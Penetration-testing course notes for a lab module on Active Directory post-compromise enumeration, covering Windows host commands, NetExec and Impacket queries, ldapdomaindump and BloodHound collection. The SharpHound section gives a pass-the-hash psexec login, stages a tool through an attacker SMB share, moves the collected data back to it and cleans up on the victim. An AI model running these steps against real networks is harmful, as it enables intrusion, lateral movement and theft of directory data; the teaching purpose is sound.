---
id: M07-STUDENT-NOTES
title: M07 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-29
tags: [active-directory, post-compromise, enumeration, ldap, bloodhound, nxc]
module: M07
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-29
---

# M07 — AD Post-Compromise Enumeration

## What This Module Is For

M06 gets you to an approved foothold or credential outcome. M07 asks: **what can this current identity and position see?**

You will confirm your current context, enumerate the local Windows host when a shell or fallback is available, enumerate the domain with approved tools, collect LDAP and BloodHound data, and prepare a clear handoff to M08.

> [!danger] Scope boundary
> Use these workflows only inside the assigned isolated LAB-03 environment. Do not run them against public, production, third-party, or unassigned systems. Stop immediately if the target, domain, address, account, or graph data does not match your assigned lab.

## Starting Point

The normal M07 starting point is:

```text
Low-privileged domain credential from M06
+ optional instructor-provided Windows shell fallback
```

If no host is specified, examples default to `heisenberg`. Your instructor may select a different LAB-03 workstation.

Create your artifact folders:

```bash
mkdir -p ~/labs/play-ground/m07/{host,nxc,impacket,ldap,bloodhound,screenshots,notes}
```

Do not record plaintext passwords, hashes, or unnecessary credential material in your evidence.

## Enumeration Is a Cycle

Enumeration is not one command or one phase. It repeats whenever your context changes.

```text
New credential → new visibility
New host       → new local context
New group      → new permissions
New data       → new M08 question
```

> [!abstract] M07 decision model
> 1. Confirm who and where you are.
> 2. Decide whether the next question is local host context or domain context.
> 3. Use the least complex approved method that answers the question.
> 4. Preserve enough evidence to support your conclusion.
> 5. Stop before attack execution.

## Host / Windows Shell Enumeration

Host enumeration answers local questions about the Windows system you are on or the Windows system your instructor is demonstrating.

Ask:

- Who is the current user?
- What host is this?
- Is it domain joined?
- What groups and privileges are present?
- What network configuration exists?
- What shares, sessions, services, or scheduled tasks are visible?

### Identity and domain context

```cmd
# Shows the current user context.
whoami

# Shows current user context plus groups, privileges, and security identifiers.
whoami /all

# Shows the computer hostname.
hostname

# Shows the Windows domain or workgroup for the current user.
echo %USERDOMAIN%

# Shows the current username.
echo %USERNAME%

# Shows the local computer name.
echo %COMPUTERNAME%
```

Record the current user, domain or local machine context, hostname, and logon server when present.

> [!warning] Local identity is not domain identity
> `LOSPOLLOS\user`, `HEISENBERG\user`, and `.\user` describe different identity contexts. Do not treat local and domain accounts as interchangeable.

### System and network context

```cmd
# Shows detailed system information, including OS version, patches, uptime, domain/workgroup, and hardware summary.
systeminfo

# Shows detailed network adapter configuration, including IP addresses, DNS servers, DHCP status, and MAC addresses.
ipconfig /all

# Shows the local routing table.
route print

# Shows the ARP cache, mapping nearby IP addresses to MAC addresses.
arp -a

# Shows active network connections and listening ports with process IDs.
netstat -ano
```

Use this to confirm the host role, interfaces, routes, nearby systems, and listening or connected ports. Do not pivot from these observations in M07.

### Local accounts, groups, shares, and mapped drives

```cmd
# Lists local user accounts.
net user

# Lists local groups.
net localgroup

# Lists members of the local Administrators group.
net localgroup administrators

# Lists shared folders and administrative shares on the local computer.
net share

# Shows mapped network drives and active network connections.
net use
```

Record group and share observations that may become M08 questions. Do not browse unrelated data.

### Services, processes, and scheduled tasks

```cmd
# Lists running processes.
tasklist

# Lists running processes and the services hosted inside each process.
tasklist /svc

# Lists active services.
sc query

# Lists all services, including stopped services.
sc query state= all

# Lists services with name, display name, state, startup mode, service account, and executable path.
wmic service get name,displayname,state,startmode,startname,pathname
```

```cmd
# Shows scheduled tasks in detailed list format.
schtasks /query /fo LIST /v
```

Services and scheduled tasks help describe the host. They are not permission to exploit or modify services in M07.

### File-system context

```cmd
# Lists the contents of the root of the C: drive.
dir C:\

# Lists user profile directories.
dir C:\Users

# Lists contents of the Public user profile.
dir C:\Users\Public

# Lists contents of the ProgramData directory, commonly used for application-wide data.
dir C:\ProgramData
```

Keep this shallow. You are confirming structure and context, not collecting data.

### PowerShell when available

```powershell
# Shows the Windows domain or workgroup for the current user.
$env:USERDOMAIN

# Shows the current username.
$env:USERNAME

# Shows the logon server used for the current session.
$env:LOGONSERVER

# Lists local user accounts.
Get-LocalUser

# Lists local groups.
Get-LocalGroup

# Lists members of the local Administrators group.
Get-LocalGroupMember Administrators

# Lists running processes.
Get-Process

# Lists services and their status.
Get-Service

# Lists scheduled tasks.
Get-ScheduledTask

# Shows IP configuration for network adapters.
Get-NetIPConfiguration

# Shows current TCP connections and listening ports.
Get-NetTCPConnection
```

> [!tip] Evidence habit
> Capture exact command, host, timestamp, and short interpretation. A screenshot or pasted output is not complete unless you also explain what it proves.

## Domain Enumeration

Domain enumeration asks what the current domain credential can see through SMB, LDAP, RPC, and related services.

Ask:

- What domain and DC are in use?
- What users, groups, and computers are visible?
- What shares are accessible?
- What password policy is visible?
- What relationships should be handed to M08?

> [!info] Normal domain users can often read many directory objects
> Read access does not mean write access. Seeing a user, group, computer, SPN, or relationship does not mean you are authorized to exploit it in M07.

## NXC / Impacket

NXC is the primary student workflow in M07. Impacket appears as a focused protocol-tool family that you will see again later.

### Common NXC commands

```bash
# Validate credentials / identify SMB hosts
nxc smb <TARGET_IP_OR_CIDR> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>'

# Enumerate SMB shares and access
nxc smb <TARGET_IP_OR_CIDR> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --shares

# Enumerate domain users
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --users

# Enumerate domain groups
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --groups

# Enumerate domain computers
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --computers

# Check domain password policy
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --pass-pol
```

```bash
# LDAP-based users / groups / computers enumeration
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --users
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --groups
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --computers

# List domain controllers
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --dc-list

# Get domain SID
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --get-sid
```

Instructor demonstration only:

```bash
# BloodHound collection through NXC
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --bloodhound -c All --dns-server <DC_IP>

# Optional: identify AD CS / certificate services
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' -M adcs
```

> [!warning] AD CS and SPNs are awareness items in M07
> AD CS identification and SPN listing can identify later questions. Exploiting certificate templates, requesting Kerberos tickets, and cracking tickets are not M07 activities.

### Common Impacket commands

Your instructor may demonstrate selected Impacket commands. You are not required to execute all of them.

```bash
# Enumerate AD users
impacket-GetADUsers <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP> -all

# Enumerate AD computers
impacket-GetADComputers <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP>

# Enumerate SIDs / users / groups through SAMR
impacket-lookupsid <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<DC_IP>

# Enumerate domain shares via SMB
impacket-smbclient <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<TARGET_IP>

# Query RPC information
impacket-rpcdump <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<TARGET_IP>

# Check service principal names, enumeration only
impacket-GetUserSPNs <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP>
```

> [!danger] Do not request or crack Kerberos tickets in M07
> `GetUserSPNs` is included here only as an enumeration and awareness example. Ticket requesting and cracking belong to M08 when explicitly authorized.

## LDAPDOMAINDUMP

`ldapdomaindump` collects readable Active Directory information over LDAP with valid domain credentials. It is useful because it produces static artifacts you can inspect and preserve.

Run the approved course workflow:

```text
ldapdomaindump <dc-ip> -u '<domain>\<user>' -p <password>
```

Useful options:

```text
--minimal    collect a smaller attribute set, useful for large domains
-r           resolve computer hostnames to IPs; can create more DNS traffic
--no-json    disable JSON output
--no-html    disable HTML output
--no-grep    disable greppable output
```

Typical output includes:

```text
domain_users.html / .json / .grep
domain_groups.html / .json / .grep
domain_computers.html / .json / .grep
domain_policy.html / .json / .grep
domain_trusts.html / .json / .grep
domain_users_by_group.html
domain_computers_by_os.html
```

`ldapdomaindump` is better for quick LDAP inventory and readable static reports. BloodHound is better for graph-based relationship analysis.

> [!tip] What to inspect first
> Start with users, groups, computers, policy, and grouped membership views. Record one observation and the file that supports it.

> [!warning] Do not treat ldd2bloodhound as the modern CE path
> ldapdomaindump includes an old BloodHound conversion utility, but that conversion targets very old BloodHound formats. Use the approved BloodHound CE collector path for M07.

## BloodHound

BloodHound shows Active Directory relationships as a graph. It helps answer relationship questions such as:

- Which groups is this user in?
- Which computers are related to this user or group?
- Is there a local-administrator relationship?
- What question should M08 test next?

BloodHound does not replace evidence, authorization, or judgment.

### Quick steps: BloodHound CE on Kali using `bloodhound-start`

Your student station should already be preconfigured. The instructor will show what first-time setup looks like separately.

First-time setup concept:

```bash
sudo bloodhound-setup
```

Start BloodHound CE:

```bash
sudo bloodhound-start
```

If BloodHound says this is the first time it is running, stop and ask the instructor.

Open the local BloodHound web UI as directed by the instructor. Kali-package defaults may use an initial `admin:admin` BloodHound login, then require a password change in the local setup flow.

### Upload data into BloodHound

After collection, upload the generated `.zip` or `.json` files:

```text
Administration → Data Collection → File Ingest → Upload File(s)
```

### Bounded M07 analysis

For M07, your required BloodHound finding is only:

1. import confirmation;
2. current user node;
3. one group/computer/local-administrator relationship; and
4. one M08 candidate question.

Do not execute the path.

## BH Collectors

### Bloodhound-ce-python

This is the required student collector.

```bash
bloodhound-ce-python -u <username> -p <password> -d <domain> -ns <name-server-ip> -c <collection-method>
```

Expected output:

```text
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: <domain>
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (<dc-fqdn>:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: <dc-fqdn>
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 4 computers
INFO: Connecting to LDAP server: <dc-fqdn>
INFO: Found 10 users
INFO: Found 52 groups
INFO: Found 3 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: <host-fqdn>
INFO: Querying computer: <host-fqdn>
INFO: Querying computer: <host-fqdn>
INFO: Querying computer: <host-fqdn>
INFO: Done in 00M 14S
```

Output saved in files:

```text
<timestamp-YYYYMMDDHHMMSS>_computers.json
<timestamp-YYYYMMDDHHMMSS>_domains.json
<timestamp-YYYYMMDDHHMMSS>_groups.json
<timestamp-YYYYMMDDHHMMSS>_users.json
<timestamp-YYYYMMDDHHMMSS>_containers.json
<timestamp-YYYYMMDDHHMMSS>_gpos.json
<timestamp-YYYYMMDDHHMMSS>_ous.json
```

> [!warning] Collector compatibility
> `bloodhound-python` is the older/legacy BloodHound.py ingestor style. `bloodhound-ce-python` is the Python ingestor intended for BloodHound CE-compatible output.
>
> [!info]
> `bloodhound-python` → legacy BloodHound / older JSON format
>
> [!info]
> `bloodhound-ce-python` → BloodHound Community Edition / CE-compatible format

The `-ns <name-server-ip>` option tells `bloodhound-ce-python` to use a specific DNS server for name resolution. In the lab, this is usually the domain controller or lab DNS server. This allows domain names such as `<dc-hostname>.<domain>` to resolve correctly during collection.

Alternatively, you can provide the domain controller directly using `-dc` and the domain controller hostname.

General syntax:

```
bloodhound-ce-python -u <username> -p <password> -d <domain> -dc <dc-hostname>.<domain> -c <collection-method>
```

For hostname-based `-dc` usage to work reliably, the local `/etc/hosts` file must resolve the domain controller hostname to the correct IP address.

Example `/etc/hosts` syntax:

```
<dc-ip-address> <dc-hostname>.<domain> <dc-short-hostname>
```

Example:

```
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
```

#### Manual update `/etc/hosts` for lab name resolution

If students use hostname-based options such as `-dc <dc-hostname>.<domain>`, they must ensure the required lab hostnames resolve locally.

Edit `/etc/hosts`:

```
sudo nano /etc/hosts
```

Add entries using the following general syntax:

```
<ip-address> <fqdn> <short-hostname>
<ip-address> <fqdn> <short-hostname>
<ip-address> <fqdn> <short-hostname>
```

For example:

```
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
10.10.10.20 heisenberg.lospollos.local heisenberg
10.10.10.30 capncook.lospollos.local capncook
```

Save the file, then verify resolution:

```
getent hosts <fqdn>
getent hosts <short-hostname>
```

Example:

```
getent hosts hermanos-dc.lospollos.local
getent hosts hermanos-dc
```

#### Alternative approach using `echo` and `tee`

Students can append host entries with `echo` and `tee`.

General syntax:

```
echo "<ip-address> <fqdn> <short-hostname>" | sudo tee -a /etc/hosts
```

Example:

```
echo "10.10.10.10 hermanos-dc.lospollos.local hermanos-dc" | sudo tee -a /etc/hosts
```

To add multiple entries at once, use a heredoc with `tee`.

General syntax:

```
cat <<'EOF' | sudo tee -a /etc/hosts
<ip-address> <fqdn> <short-hostname>
<ip-address> <fqdn> <short-hostname>
<ip-address> <fqdn> <short-hostname>
EOF
```

Example:

```
cat <<'EOF' | sudo tee -a /etc/hosts
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
10.10.10.20 heisenberg.lospollos.local heisenberg
10.10.10.30 capncook.lospollos.local capncook
EOF
```

Verify the entries:

```
getent hosts <fqdn>
getent hosts <short-hostname>
```

### NXC collection

Instructor demonstration only. Use this when you are already using NetExec for LDAP/SMB enumeration and want a fast Linux-side collection path.

```text
nxc ldap <dc-ip> -u <username> -p <password> --bloodhound -c <collection-method> --dns-server <nameserver-ip>
```

Example ourput:

```text
LDAP        10.10.10.10     389    HERMANOS-DC      [*] Windows Server 2022 Build 20348 (name:HERMANOS-DC) (domain:lospollos.local) (signing:None) (channel binding:Never)
LDAP        10.10.10.10     389    HERMANOS-DC      [+] lospollos.local\w.white:Password1
LDAP        10.10.10.10     389    HERMANOS-DC      Resolved collection methods: acl, group, session, objectprops, psremote, container, trusts, rdp, dcom, localadmin
LDAP        10.10.10.10     389    HERMANOS-DC      Done in 0M 14S
LDAP        10.10.10.10     389    HERMANOS-DC      Compressing output into /home/kali/.nxc/logs/HERMANOS-DC_10.10.10.10_2026-08-29_003531_bloodhound.zip
```

### SharpHound

Instructor demonstration required. Students may try it only if the instructor approves the optional expansion.

SharpHound.exe is practical when collection needs to happen from a Windows domain-joined machine, such as a workstation or jump host.

Navigate to `SharpHound.exe` location on attacker machine, then:

```text
sudo impacket-smbserver <sharename> . -smb2support -username <username> -password <password>
```

In another terminal:
```bash
impacket-psexec <username>:<password>@<target-ip>
```

Example below uses LAB-03 specific local administrator account on Heisenberg machine with hash authentication:
```bash
impacket-psexec administrator@10.10.10.20 -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

In PsExec context:

```powershell
# cd to writable directory
C:\Windows\system32> cd c:\Users\Public\Downloads

# mount SMB share
c:\Users\Public\Downloads> net use Z: \\10.10.10.1\share /user:user pass

# copy SharpHound.exe
c:\Users\Public\Downloads> copy z:\SharpHound.exe c:\Users\Public\Downloads\SharpHound.exe

# execute SharpHound.exe and wait until collection is finished
c:\Users\Public\Downloads> ./SharpHound.exe

# check content of directory
c:\Users\Public\Downloads> dir

# move collected zip file to SMB share on attacker machine
c:\Users\Public\Downloads> move 20260828214421_BloodHound.zip Z:\20260828214421_BloodHound.zip

# cleaup on victim machine
del SharpHound.exe
del /q *.bin

# unmount share
net use Z: /delete

# if the drive is in use, force it
net use Z: /delete /y
```

Back on kali, kill `impacket-smbserver` and extract zip file:

```bash
unzip 20260828214421_BloodHound.zip
Archive:  20260828214421_BloodHound.zip
  inflating: 20260828214421_computers.json
  inflating: 20260828214421_users.json
  inflating: 20260828214421_groups.json
  inflating: 20260828214421_containers.json
  inflating: 20260828214421_domains.json
  inflating: 20260828214421_gpos.json
  inflating: 20260828214421_ous.json
  inflating: 20260828214421_rootcas.json
  inflating: 20260828214421_aiacas.json
  inflating: 20260828214421_enterprisecas.json
  inflating: 20260828214421_ntauthstores.json
  inflating: 20260828214421_certtemplates.json
  inflating: 20260828214421_issuancepolicies.json
```


> [!info]
> SharpHound.exe may be used when BloodHound collection is more practical from a Windows system, such as a domain-joined workstation or jump host. It collects Active Directory relationship data and outputs a ZIP archive that can be imported into BloodHound CE.

> [!warning]
> SharpHound is a well-known AD reconnaissance tool. Antivirus or EDR products may detect, block, quarantine, or alert on it. If that happens in M07, stop and treat it as a control observation. Do not bypass.

### Which collector to use

| Collector | Best used when | Where it runs | Main benefit | Main limitation / note |
|---|---|---|---|---|
| **NXC BloodHound collector** | You are already using NetExec for domain enumeration | Kali/Linux attack box | Convenient one-liner during LDAP/SMB enumeration | Instructor demo only in M07 |
| **bloodhound-ce-python** | You specifically need BloodHound CE-compatible output from Linux | Kali/Linux attack box | Required student collector for M07 | Best Linux-side choice when CE compatibility is the priority |
| **SharpHound.exe / SharpHound CE** | Collection must run from a Windows domain machine, workstation, or jump box | Windows target/domain-joined host | Official BloodHound CE collector | AV/EDR may detect or block it; optional student expansion only |

## Common BloodHound Output Files

Common files inside a BloodHound ZIP may include:

```text
*_users.json
*_groups.json
*_computers.json
*_domains.json
*_gpos.json
*_ous.json
*_containers.json
```

Depending on collector, version, and collection method, output may also include relationship or collection-specific data related to:

```text
sessions
local group memberships
ACL / permission relationships
domain trusts
GPO links
RDP group membership
DCOM group membership
PSRemote group membership
AD CS / certificate services data
object properties
SPN target information
SMB / LDAP / NTLM-related configuration
```

> [!important]
> If a limited collection method is selected instead of `All`, some relationship data may be missing. Limited collection can be useful for quick or quieter enumeration, but full collection is preferred when the goal is complete BloodHound attack-path analysis in an authorized lab.

## Evidence and M08 Handoff

Complete:

- `assets/exercise-files/m07-evidence-record.md`
- `assets/exercise-files/m08-handoff-template.md`

Minimum handoff:

```text
Current user and host context
Domain and DC context
NXC/LDAP summary
ldapdomaindump artifact path
BloodHound collection/import confirmation
Current user node
One relationship finding
One M08 candidate question
Actions intentionally not performed in M07
```

> [!success] Ready for M08
> You are ready when you can explain what you know, what evidence supports it, what remains uncertain, and what bounded question M08 should test next.

## Self-Check

> [!question]- What is the difference between host enumeration and domain enumeration?
> Host enumeration describes the local Windows system and current shell context. Domain enumeration describes objects, services, permissions, and relationships visible through domain protocols such as SMB and LDAP.

> [!question]- Why is BloodHound collection not the same as BloodHound analysis?
> Collection gathers data. Analysis interprets graph relationships. M07 allows bounded analysis but not attack-path execution.

> [!question]- What should you do if BloodHound shows a path to a privileged group?
> Record the relationship and create an M08 candidate question. Do not execute the path in M07.

> [!question]- What information should not appear in your evidence record?
> Plaintext passwords, hashes, unnecessary secrets, unrelated personal data, or outputs from out-of-scope systems.
